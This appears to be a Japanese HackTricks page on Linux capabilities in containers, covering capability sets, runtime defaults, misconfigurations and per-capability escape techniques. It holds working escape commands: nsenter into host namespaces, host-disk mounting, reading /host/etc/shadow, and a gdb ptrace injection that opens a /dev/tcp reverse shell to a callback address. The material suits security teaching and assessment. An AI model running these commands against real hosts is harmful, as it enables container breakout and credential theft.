# <span class="translation-source-anchor" id="linux-capabilities-in-containers"></span>コンテナ内のLinuxケイパビリティ

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>概要

Linuxケイパビリティはコンテナセキュリティにおいて最も重要な要素の一つです。微妙ながら根本的な問いに答えるものだからです。**コンテナ内で「root」とは、実際には何を意味するのでしょうか？** 通常のLinuxシステムでは、歴史的にUID 0は非常に広範な特権を意味していました。現代のカーネルでは、その特権はケイパビリティと呼ばれる小さな単位に分解されています。プロセスはrootとして実行されていても、該当するケイパビリティが削除されていれば、多くの強力な操作を実行できません。<sup>[[1]](#references)</sup>

コンテナでは、この区別が大いに活用されています。互換性や簡便さのため、コンテナ内でUID 0として起動されるワークロードは今でも数多くあります。ケイパビリティを削除しなければ、危険すぎます。ケイパビリティを削除すれば、コンテナ内のrootプロセスは通常のタスクの多くを実行しながら、より機密性の高いカーネル操作を拒否されます。そのため、コンテナのシェルに`uid=0(root)`と表示されても、自動的に「ホストのroot」や「広範なカーネル特権」を意味するわけではありません。そのroot IDが実際にどれほどの権限を持つかは、ケイパビリティセットによって決まります。

Linuxケイパビリティの完全なリファレンスと、悪用例については、こちらを参照してください：

{{#ref}}
../../../interesting-files-permissions/linux-capabilities.md
{{#endref}}

## <span class="translation-source-anchor" id="operation"></span>動作

ケイパビリティは、許可、実効、継承可能、アンビエント、バウンディングなど、複数のセットで管理されます。多くのコンテナ評価では、各セットのカーネル上の厳密な意味よりも、実際に重要となる次の問いのほうが重要です：**このプロセスが今すぐ正常に実行できる特権操作は何か、また、将来さらに特権を得る可能性はまだあるのか？** <sup>[[1]](#references)</sup>

これが重要なのは、多くのブレイクアウト手法が、実際にはコンテナの問題に見せかけたケイパビリティの問題だからです。`CAP_SYS_ADMIN`を持つワークロードは、通常のコンテナ内rootプロセスが触れるべきではない、膨大なカーネル機能にアクセスできます。`CAP_NET_ADMIN`を持つワークロードは、ホストのネットワーク名前空間も共有している場合、はるかに危険になります。`CAP_SYS_PTRACE`を持つワークロードは、ホストのPID共有を通じてホストのプロセスを参照できる場合、さらに注意が必要です。DockerやPodmanでは`--pid=host`のように指定されます。Kubernetesでは通常`hostPID: true`のように指定されます。

つまり、ケイパビリティセットを単独で評価することはできません。名前空間、seccomp、MACポリシーとあわせて確認する必要があります。

## <span class="translation-source-anchor" id="lab"></span>実習

コンテナ内でケイパビリティを直接調べる方法は次のとおりです：

```bash
docker run --rm -it debian:stable-slim bash
apt-get update && apt-get install -y libcap2-bin
capsh --print
```

より制限の厳しいコンテナと、すべてのケイパビリティを追加したコンテナを比較することもできます：

```bash
docker run --rm debian:stable-slim sh -c 'grep CapEff /proc/self/status'
docker run --rm --cap-add=ALL debian:stable-slim sh -c 'grep CapEff /proc/self/status'
```

限定的な追加の効果を見るには、いったんすべてを削除し、機能を1つだけ戻してみてください:

```bash
docker run --rm --cap-drop=ALL --cap-add=NET_BIND_SERVICE debian:stable-slim sh -c 'grep CapEff /proc/self/status'
```

こうした小さな実験を通じて、ランタイムが単に「privileged」というブール値を切り替えているのではないことがわかります。プロセスが実際に利用できる特権の範囲を形作っているのです。

## <span class="translation-source-anchor" id="high-risk-capabilities"></span>リスクの高いケイパビリティ

ケイパビリティがエスケープの手段となるのは、その操作が**ホストの管理下にあるリソース**に及ぶ場合に限られます。よく見られるリスクの高い組み合わせは次のとおりです:

- **`CAP_SYS_ADMIN`** と、ホストPID、ブロックデバイス、または書き込み可能なカーネル制御経路。対象のマウント名前空間に参加するには、さらに`CAP_SYS_CHROOT`が必要です。ブロックデバイスベースのファイルシステムをマウントするには、初期ユーザー名前空間で`CAP_SYS_ADMIN`が必要です。
- **`CAP_SYS_PTRACE`** と、ホストPIDの可視性およびアタッチ可能なホストプロセス。ptraceによるインジェクションに`CAP_SYS_ADMIN`は不要です。
- **`CAP_DAC_OVERRIDE`または`CAP_DAC_READ_SEARCH`** と、アクセス可能なホストファイルシステム。これらのケイパビリティは異なるDACチェックを回避しますが、ホストファイルシステムのビューを作り出すわけではありません。
- 初期ユーザー名前空間での **`CAP_SYS_MODULE`** と、受け入れ可能でカーネルと互換性のあるモジュール。通常のLinuxコンテナはノードのカーネルを共有します。VMやユーザー空間カーネルを使うランタイムでは、この境界が変わります。
- 初期ユーザー名前空間での **`CAP_MKNOD`** と、デバイスcgroupがすでに許可している実際のホストデバイス。デバイスノードを作成しても、デバイスcgroupは回避できません。
- **`CAP_SYS_RAWIO`** と、公開されていて使用可能なメモリ、I/Oポート、PCI、またはデバイス制御インターフェース。
- ホストを再起動するには **`CAP_SYS_BOOT`** と初期PID名前空間が必要です。また、カーネルを置き換えるには、使用可能で許可されたkexec経路が必要です。
- ノードのネットワーク状態を直接制御するには、ホストのネットワーク名前空間で **`CAP_NET_ADMIN`** が必要です。**`CAP_NET_RAW`** はプロトコル固有のエスケープに関与することがありますが、rawソケットだけでノードのシェルが得られるわけではありません。

`CAP_SYS_CHROOT`は、単独でエスケープを可能にするケイパビリティとして意図的に挙げていません。マウント名前空間の`setns()`で必要になることがあり、すでにアクセス可能なホストツリーを使いやすくすることもあります。しかし、`chroot()`だけでそのツリーが見えるようになったり、新たなファイルシステム権限が付与されたりすることはありません。同様に、`CAP_BPF`と`CAP_PERFMON`は強力なテレメトリ機能とカーネルの攻撃対象領域をもたらしますが、別個のカーネル脆弱性がなければ、通常の操作で汎用的なコンテナエスケープが可能になるわけではありません。

## <span class="translation-source-anchor" id="runtime-usage"></span>ランタイムでの利用

Docker、Podman、containerdベースのスタック、CRI-Oはいずれもケイパビリティ制御を使用しますが、デフォルト設定や管理インターフェースはそれぞれ異なります。Dockerでは、`--cap-drop`や`--cap-add`などのフラグで直接設定できます。Podmanにも同様の制御機能があり、追加の安全策としてrootless実行と組み合わせるのが一般的です。Kubernetesでは、Podまたはコンテナの`securityContext`を通じてケイパビリティの追加と削除を指定します。低レベルのランタイムでは、その結果得られるセットをOCIランタイム設定で表現します。LXCやIncusなどのシステムコンテナ環境もケイパビリティ制御に依存していますが、ホストとの統合がより広範なため、アプリケーションコンテナの場合よりも積極的にデフォルト設定を緩める誘惑に駆られることがあります。 <sup>[[2]](#references)</sup> <sup>[[3]](#references)</sup> <sup>[[4]](#references)</sup> <sup>[[5]](#references)</sup> <sup>[[6]](#references)</sup>

これらすべてに共通する原則は、技術的に付与可能なケイパビリティが、必ずしも付与すべきものとは限らないということです。実際のインシデントの多くは、より厳格な設定でワークロードが失敗し、チームが急場しのぎの対応を必要としたために、運用担当者がケイパビリティを追加したことから始まります。

## <span class="translation-source-anchor" id="misconfigurations"></span>設定ミス

最もわかりやすい誤りは、Docker/Podman形式のCLIで **`--cap-add=ALL`** を指定することですが、それだけではありません。実際には、「アプリケーションを動作させる」ために、名前空間、seccomp、マウントへの影響を理解しないまま、特に `CAP_SYS_ADMIN` のような非常に強力な機能を1つか2つ付与してしまうことのほうが、よくある問題です。もう1つよくある失敗パターンは、追加のケイパビリティとホスト名前空間の共有を組み合わせることです。DockerやPodmanでは、これは `--pid=host`、`--network=host`、または `--userns=host` のように設定されます。Kubernetesでは通常、`hostPID: true` や `hostNetwork: true` などのワークロード設定によって、同等の露出が生じます。これらの組み合わせはいずれも、そのケイパビリティが実際に及ぼす影響の範囲を変えます。

ワークロードが完全な `--privileged` ではないため、依然として十分に制限されていると管理者が考えるケースもよく見られます。それが正しい場合もありますが、実質的なセキュリティ状態がすでに特権付きに十分近く、運用上はその違いが意味をなさなくなっている場合もあります。

## <span class="translation-source-anchor" id="abuse"></span>悪用

まず、実効ケイパビリティセット、ユーザー名前空間のマッピング、seccompの状態、名前空間、マウント、デバイスを記録します。こうしたコンテキストがなければ、ケイパビリティ名だけでエスケープが可能だとは証明できません。

```bash
capsh --print
grep -E 'Cap(Inh|Prm|Eff|Bnd|Amb)|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map /proc/self/gid_map
ls -l /proc/self/ns
findmnt
```

### <span class="translation-source-anchor" id="cap_sys_admin-namespaces-and-block-devices"></span>`CAP_SYS_ADMIN`：名前空間とブロックデバイス

ホストPIDが見える状態では、`CAP_SYS_ADMIN`を使ってホストの名前空間に入れます。マウント名前空間を操作するには、呼び出し元のユーザー名前空間における `CAP_SYS_CHROOT` も必要です。

**ケイパビリティと制約を確認する：**

```bash
capsh --print | grep -E 'cap_sys_admin|cap_sys_chroot'
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map /proc/self/gid_map
```

**対象を列挙する：** コンテナ／Podの設定、またはホストのプロセス一覧だと明確に分かるものから、ホストPIDが共有されていることを確認し、次に対象の名前空間を調べます。プライベートPID名前空間にもローカルのPID 1は存在するため、それだけではホストPIDの共有を証明できません。

```bash
ps -eo pid,user,comm,args
target_pid=1
tr '\0' ' ' <"/proc/${target_pid}/cmdline"; echo
ls -l "/proc/${target_pid}/ns/"{mnt,pid,net,ipc,uts,user}
```

**名前空間経由の手段を利用する：**

```bash
nsenter --target 1 --mount --uts --ipc --net --pid -- /bin/sh
id
findmnt /
```

ケイパビリティのチェックは、対象を所有するユーザー名前空間で成功する必要があります。`--pid=host` またはKubernetesの `hostPID: true` は可視性を提供するだけで、ケイパビリティを付与するものではありません。

ブロックデバイスを使う別の手段では、まず候補を**列挙**し、次に検証済みの候補を最初は読み取り専用でマウントして、アクセス可能なファイルシステムを**利用**します。

```bash
lsblk -o NAME,PATH,TYPE,SIZE,FSTYPE,MOUNTPOINTS
node_root_device=/dev/vda1  # Replace with the validated candidate.
mkdir -p /mnt/hostdisk
mount -o ro "${node_root_device}" /mnt/hostdisk
cat /mnt/hostdisk/etc/hostname
umount /mnt/hostdisk
```

デバイスノードが存在し、デバイスcgroupで許可されている必要があります。また、ブロックファイルシステムのマウントには、初期ユーザー名前空間での `CAP_SYS_ADMIN` が必要です。すでに `/host` にバインドマウントされたホストのrootは、`CAP_SYS_ADMIN`が**なくても**ホストにアクセスできる状態です。`chroot /host` は利便性を高めるだけのものであり、別途 `CAP_SYS_CHROOT` が必要です。

### <span class="translation-source-anchor" id="reachable-host-root-direct-filesystem-execution"></span>到達可能なホストroot：ファイルシステムを直接実行する

ホストのrootがすでに `/host` にマウントされている場合は、まずマウントを確認し、その既存のアクセスを直接使います。この方法に `CAP_SYS_ADMIN` は必要ありません。

```bash
findmnt -T /host -o TARGET,SOURCE,FSTYPE,OPTIONS
ls -la /host
chroot /host /bin/bash
```

`chroot()` が使えなくても、ホストのバイナリがコンテナのアーキテクチャおよびローダーと互換性があれば、多くの場合、マウントされたツリー経由で呼び出せます。

```bash
/host/bin/bash -p
export PATH=/host/usr/sbin:/host/usr/bin:/host/sbin:/host/bin:$PATH
```

`/host` 以下での直接的な読み書きは、すでにホストのファイルシステムを侵害している状態です。`chroot()` やホストのバイナリの実行は、そのアクセスをより便利にするだけです。どちらもホストのマウントを作成したり、読み取り専用マウントやMACポリシーを迂回したりするものではありません。

### <span class="translation-source-anchor" id="cap_sys_ptrace-host-process-injection"></span>`CAP_SYS_PTRACE`：ホストプロセスへのインジェクション

ホストPIDが見え、対象のユーザー名前空間で `CAP_SYS_PTRACE` があれば、GDBを使って許可されたホストプロセスに `system()` を呼び出させることができます。`CAP_SYS_ADMIN` は必要ありません。

**ケイパビリティとアタッチ制御を確認する：**

```bash
capsh --print | grep cap_sys_ptrace
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map
cat /proc/sys/kernel/yama/ptrace_scope 2>/dev/null
```

**使い捨て可能な対象を列挙して選ぶ：** 設定、またはノード上のプロセス一覧だと明確に分かるものから、ホストPIDが共有されていることを確認します。PID 1や重要なデーモンは絶対に選ばないでください。

```bash
ps -eo pid,user,comm,args
target_pid=<approved-lab-process-pid>
readlink "/proc/${target_pid}/exe"
grep -E '^(Name|Uid|Gid|TracerPid|NoNewPrivs|Seccomp):' \
  "/proc/${target_pid}/status"
```

**選択したプロセスを利用する：**

```bash
# On a reachable assessment system:
nc -lvnp 4444

# In the container:
callback_ip=192.0.2.10
callback_port=4444
gdb -q -nx -batch -p "${target_pid}" \
  -ex "call (int) system(\"bash -c 'bash -i >& /dev/tcp/${callback_ip}/${callback_port} 0>&1'\")" \
  -ex detach
```

対象にアタッチでき、使用可能な`system()`シンボルとBashペイロードへのパスが必要です。Yama、ダンプ不可状態、seccomp、ユーザー名前空間、MACポリシーによって、この連鎖が阻止される場合があります。GDBはアタッチ中に対象を停止させるため、使い捨てのラボプロセスのみを使用してください。

### <span class="translation-source-anchor" id="cap_dac_override-and-cap_dac_read_search-protected-host-files"></span>`CAP_DAC_OVERRIDE`と`CAP_DAC_READ_SEARCH`：保護されたホストファイル

これらのケーパビリティでホストのファイルシステムを公開できるわけではありません。`/host`がすでにホストのマウントである場合、`CAP_DAC_READ_SEARCH`は読み取り／検索時のDACチェックを回避でき、`CAP_DAC_OVERRIDE`はさらに通常の書き込みチェックも回避できます。

**ケーパビリティを確認します：**

```bash
capsh --print | grep -E 'cap_dac_override|cap_dac_read_search'
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
```

**公開されているホストファイルシステムと対象の権限を列挙します：**

```bash
findmnt -T /host -o TARGET,SOURCE,FSTYPE,OPTIONS
stat -c 'owner=%u:%g mode=%A path=%n' \
  /host/etc/shadow /host/root /host/var/lib/kubelet 2>/dev/null
find /host/var/lib/kubelet -maxdepth 3 -type f -readable -ls 2>/dev/null | head
```

使い捨てのラボ環境で**読み取りと書き込みの回避を試します**：

```bash
head -n 1 /host/etc/shadow
printf 'DAC proof from uid=%s\n' "$(id -u)" >/host/root/ht-dac-proof
rm /host/root/ht-dac-proof
```

読み取り専用マウントとLSMルールは引き続き適用されます。`CAP_DAC_READ_SEARCH`は`open_by_handle_at()`の実行も許可しますが、Shockerのようなブレークアウトには、同じ基盤ファイルシステムに対するマウントファイル記述子に加え、有効なハンドルまたは特定可能なハンドル、互換性のあるファイルシステム／ストレージ構成、およびランタイムやLSMによる阻止がないことが必要です。マウント名前空間の外にあるすべてのファイルシステムへ、無制限にアクセスできるわけではありません。

### <span class="translation-source-anchor" id="cap_sys_module-shared-kernel-execution"></span>`CAP_SYS_MODULE`：共有カーネルでの実行

通常のLinuxコンテナでは、読み込みが許可されたモジュールは共有ホストカーネル上で実行されます。

**ケーパビリティとユーザー名前空間の適用範囲を確認します：**

```bash
capsh --print | grep cap_sys_module
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map
```

**モジュール読み込みの前提条件を列挙します：**

```bash
uname -r
cat /proc/sys/kernel/modules_disabled
cat /sys/kernel/security/lockdown 2>/dev/null
grep -E 'CONFIG_MODULES=|CONFIG_MODULE_SIG(_FORCE)?=' \
  "/boot/config-$(uname -r)" 2>/dev/null
modinfo /lab/ht-proof.ko
```

**互換性を確認し、事前にレビュー済みの検証用モジュールのみを、使い捨てのノードで利用します：**

```bash
insmod /lab/ht-proof.ko
grep '^ht_proof ' /proc/modules
rmmod ht_proof
```

このケーパビリティは初期ユーザー名前空間で有効でなければなりません。カーネルのバージョンと設定、モジュール署名、ロックダウン、seccomp、LSMポリシーによって、読み込みが許可されている必要があります。Kata、gVisor、Hyper-V分離などのランタイムでは、ワークロードが到達するカーネル境界が変わります。

### <span class="translation-source-anchor" id="cap_mknod-create-a-permitted-device-handle"></span>`CAP_MKNOD`：許可されたデバイスハンドルの作成

`CAP_MKNOD`はデバイスノードを作成しますが、デバイスcgroupによる制限は回避できません。デバイスの作成は名前空間化されないため、このケーパビリティは初期ユーザー名前空間で有効でなければなりません。

**ケーパビリティとユーザー名前空間の適用範囲を確認します：**

```bash
capsh --print | grep cap_mknod
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map
```

**実際のデバイス、メジャー／マイナー番号、参照可能なcgroup v1の許可リストを列挙します：**

```bash
lsblk -o NAME,PATH,TYPE,SIZE,FSTYPE,MOUNTPOINTS 2>/dev/null
for device_file in /sys/class/block/*/dev; do
  printf '%s %s\n' "${device_file}" "$(cat "${device_file}")"
done
cat /sys/fs/cgroup/devices/devices.list 2>/dev/null
```

**検証済みのext系候補を読み取り専用で調べます：**

```bash
node_block_name=vda1                       # Replace with the validated candidate.
device_numbers=$(cat "/sys/class/block/${node_block_name}/dev")
device_major=${device_numbers%:*}
device_minor=${device_numbers#*:}
mknod /dev/ht-node-root b "${device_major}" "${device_minor}"
debugfs -R 'cat /etc/hostname' /dev/ht-node-root
rm /dev/ht-node-root
```

他のファイルシステムには、対応する読み取り専用ツールが必要です。デバイスをマウントするには、さらに`CAP_SYS_ADMIN`が必要です。作成したノードを開く際の`Operation not permitted`は、通常、デバイスcgroupによるブロックが残っていることを示します。cgroup v2では、デバイスアクセスは一般にBPFで制御され、`devices.list`ファイルは存在しません。そのため、正常にオープンできるかどうかが決定的なテストになります。

### <span class="translation-source-anchor" id="cap_sys_rawio-exposed-raw-io-interface"></span>`CAP_SYS_RAWIO`：公開されたraw I/Oインターフェース

汎用的に使えるペイロードはありません。有効なアドレスとその作用は、ハードウェアとカーネル設定によって異なります。

**ケイパビリティとユーザー名前空間のスコープを確認します：**

```bash
capsh --print | grep cap_sys_rawio
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map
```

**公開されているrawインターフェース、ハードウェア、ドライバーを列挙します：**

```bash
ls -l /dev/mem /dev/port 2>/dev/null
lspci -nnk 2>/dev/null
find /sys/bus/pci/devices -maxdepth 2 -name 'resource*' -ls 2>/dev/null
```

**特定したデバイスとアドレス範囲について、承認済みの検証方法のみを使って悪用します。** `/dev/mem`がラボで承認されたインターフェースである場合、このテンプレートで内容を出力せずにノードメモリの開示を実証できます：

```bash
approved_physical_address=<lab-provided-decimal-address>
approved_byte_count=<lab-provided-size>
dd if=/dev/mem of=/tmp/ht-rawio-proof.bin bs=1 \
  skip="${approved_physical_address}" count="${approved_byte_count}" status=none
wc -c /tmp/ht-rawio-proof.bin
sha256sum /tmp/ht-rawio-proof.bin
rm /tmp/ht-rawio-proof.bin
```

一部のMMIO領域を読み取ると副作用が生じる可能性があるため、アドレスはラボのハードウェアマップから取得する必要があります。汎用のメモリ書き込みコマンドは誤解を招き、危険です。同じアドレスでも、あるマシンでは無害でも、別のマシンではハードウェアやカーネルメモリを制御する可能性があります。デバイスcgroup、ファイルシステムのアクセス許可、厳格な`/dev/mem`制限、カーネルロックダウン、仮想化、LSMポリシーによって、有用なアクセスが一般に阻止されます。

### <span class="translation-source-anchor" id="cap_sys_boot-namespace-reboot-or-kernel-replacement"></span>`CAP_SYS_BOOT`：名前空間の再起動またはカーネルの置き換え

プライベートPID名前空間では、`reboot()`はホストを再起動せず、その名前空間のinitプロセスを終了させます。そのため、ホスト再起動の影響を実証するには、通常はホストPID共有を通じて初期PID名前空間にアクセスする必要があります。kexecを使う場合も、互換性のあるカーネルイメージと、ロックダウン／署名ポリシーが許可されていることが必要です：

**ケイパビリティを確認します：**

```bash
capsh --print | grep cap_sys_boot
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map
```

**PID名前空間とkexecの前提条件を列挙します：** PID名前空間へのリンクだけではノードの初期名前空間かどうかは分からないため、ワークロード設定でホストPIDが共有されていることを確認します。

```bash
ps -p 1 -o pid,user,comm,args
readlink /proc/self/ns/pid
command -v kexec 2>/dev/null
cat /sys/kernel/security/lockdown 2>/dev/null
```

**使い捨てのラボノードを再起動することが明示的な演習である場合に限り、悪用します：**

```bash
sync
reboot -f
```

ケイパビリティを実証するだけのために、共有ノードでそのコマンドを実行したり、カーネルを読み込んだりしないでください。プライベートPID名前空間では、その名前空間のinitプロセスだけが終了し、ホストへの影響は実証されません。

### <span class="translation-source-anchor" id="cap_net_admin-and-cap_net_raw-host-network-paths"></span>`CAP_NET_ADMIN`および`CAP_NET_RAW`：ホストネットワーク経由の経路

`CAP_NET_ADMIN`の影響範囲は、現在のネットワーク名前空間に限られます。

**ケイパビリティと制限を確認します：**

```bash
capsh --print | grep -E 'cap_net_admin|cap_net_raw'
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
```

**現在のネットワークを列挙し、ワークロード設定でホストネットワークが使われていることを確認します：**

```bash
readlink /proc/self/ns/net
ip -brief address
ip route
nft list ruleset 2>/dev/null || iptables-save 2>/dev/null
```

**`CAP_NET_ADMIN`を可逆的な方法で検証します：** ホストネットワークを使っている場合、一時的なインターフェースはノードのインターフェースです。

```bash
ip link add ht-net-admin-proof type dummy
ip addr add 192.0.2.1/32 dev ht-net-admin-proof
ip link set ht-net-admin-proof up
ip -brief addr show ht-net-admin-proof
ip link delete ht-net-admin-proof
```

`CAP_NET_RAW`ではRAWソケットとPACKETソケットを使用できますが、汎用的なホストシェルが得られるわけではありません。文書化されたGCE攻撃チェーンを**列挙する**には、メタデータへの経路を確認し、暗号化されていないゲストエージェントの通信を観測できるかを調べます：

```bash
ip route get 169.254.169.254
tcpdump -ni any -c 20 'host 169.254.169.254'
```

該当する前提条件が満たされている場合、[GCP - Network Docker Escape](https://cloud.hacktricks.wiki/en/pentesting-cloud/gcp-security/gcp-privilege-escalation/gcp-network-docker-escape.html)に記載された環境固有の攻撃チェーンを**悪用します**：リクエストとシーケンス状態を捕捉し、SSHキーを含む偽造メタデータ応答を注入してから、ホストへのアクセスを検証します。この攻撃チェーンには、root、ホストネットワーク、`CAP_NET_ADMIN`、`CAP_NET_RAW`、暗号化されていないGCEメタデータ通信、および競合を仕掛けられるゲストエージェントのリクエストが必要でした。現在の通信方式やエージェントの動作では、成立しない可能性があります。

### <span class="translation-source-anchor" id="local-origin-restrictions-and-interface-addresses"></span>ローカル発信元の制限とインターフェースアドレス

リスナーは、接続元が`127.0.0.1`の場合は拒否する一方、同じネットワーク名前空間に割り当てられた別のアドレスを見落としていることがあります。リスナーにそのインターフェースから到達できる場合、ループバック接続と、既存の非ループバックローカルアドレスにバインドした接続を比較します。`CAP_NET_ADMIN`があれば現在の名前空間でインターフェースを設定できる場合がありますが、適切なアドレスがすでに割り当てられていれば必要ありません。`CAP_NET_RAW`は通常のTCP接続に必要ありません。これはソースアドレスの分類に関する失敗であり、コンテナからの脱出でも、アプリケーションが特権リクエストを許可する証拠でもありません。<sup>[[1]](#references)[[7]](#references)</sup>

WebSocketリスナーの場合、有効なHTTP `101 Switching Protocols`レスポンスは、オープニングハンドシェイクが完了したことを示します。その後のアプリケーションレベルのエラーは、接続がハンドラーに到達したことを示す場合があります。いずれのレスポンスも、認証や要求された操作が成功したことを証明するものではありません。<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="checks"></span>確認項目

ケイパビリティを確認する目的は、生の値をダンプすることだけではなく、そのプロセスに現在の名前空間やマウントの状況を危険なものにするだけの権限があるかどうかを理解することです。

```bash
capsh --print                    # Human-readable capability sets and securebits
grep '^Cap' /proc/self/status    # Raw kernel capability bitmasks
```

注目すべき点：

- `capsh --print`は、`cap_sys_admin`、`cap_sys_ptrace`、`cap_net_admin`、`cap_sys_module`などの高リスクなケイパビリティを見つける最も簡単な方法です。
- `CapEff`行（`/proc/self/status`内）は、他のセットで利用できる可能性があるものではなく、現在実際に有効なケイパビリティを示します。
- コンテナがホストのPID、ネットワーク、またはユーザー名前空間を共有している場合や、書き込み可能なホストマウントがある場合、ケイパビリティのダンプはさらに重要になります。

生のケイパビリティ情報を収集したら、次はその解釈です。プロセスがrootか、ユーザー名前空間が有効か、ホストの名前空間を共有しているか、seccompが適用されているか、AppArmorまたはSELinuxによる制限がまだプロセスに課されているかを確認します。ケイパビリティセットだけでは全体像の一部にすぎませんが、同じような開始条件なのに、あるコンテナのブレイクアウトは成功し、別のものは失敗する理由を説明する要素となることがよくあります。

## <span class="translation-source-anchor" id="runtime-defaults"></span>実行時のデフォルト設定

| ランタイム／プラットフォーム | デフォルトの状態 | デフォルトの動作 | よくある手動での弱体化 |
| --- | --- | --- | --- |
| Docker Engine | デフォルトでケイパビリティセットを縮小 | Dockerはケイパビリティのデフォルト許可リストを保持し、それ以外を削除します | `--cap-add=<cap>`, `--cap-drop=<cap>`, `--cap-add=ALL`, `--privileged` |
| Podman | デフォルトでケイパビリティセットを縮小 | Podmanコンテナはデフォルトで非特権であり、縮小されたケイパビリティモデルを使用します | `--cap-add=<cap>`, `--cap-drop=<cap>`, `--privileged` |
| Kubernetes | 変更されない限り、ランタイムのデフォルト設定を継承 | `securityContext.capabilities`が指定されていない場合、コンテナにはランタイムのデフォルトのケイパビリティセットが付与されます | `securityContext.capabilities.add`を使用し、`drop: [\"ALL\"]`や`privileged: true`を設定しない場合 |
| Kubernetes 上の containerd / CRI-O | 通常はランタイムのデフォルト | 実効セットはランタイムとPod仕様の組み合わせによって決まります | Kubernetesの行と同様です。OCI/CRIを直接設定してケイパビリティを明示的に追加することもできます |

Kubernetesでは、APIが単一の汎用的なデフォルトのケイパビリティセットを定義していない点が重要です。Podでケイパビリティを追加も削除もしていない場合、ワークロードはそのノードのランタイムのデフォルトを継承します。

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [capabilities(7) - Linuxマニュアルページ](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [2] [Open Container Initiative - Linuxコンテナ設定](https://github.com/opencontainers/runtime-spec/blob/main/config-linux.md#process)
- [3] [Docker Docs - Runtime privilege and Linux capabilities](https://docs.docker.com/engine/containers/run/#runtime-privilege-and-linux-capabilities)
- [4] [Kubernetesドキュメント - コンテナのケイパビリティを設定する](https://kubernetes.io/docs/tasks/configure-pod-container/security-context/#set-capabilities-for-a-container)
- [5] [Podmanドキュメント - `--cap-add`および`--cap-drop`](https://docs.podman.io/en/latest/markdown/podman-run.1.html#cap-add-capability)
- [6] [Incusドキュメント - セキュリティ](https://linuxcontainers.org/incus/docs/main/explanation/security/)
- [7] [ip(7) - Linux IPv4プロトコル実装](https://man7.org/linux/man-pages/man7/ip.7.html)
- [8] [RFC 6455 - WebSocketプロトコル](https://www.rfc-editor.org/rfc/rfc6455.html)
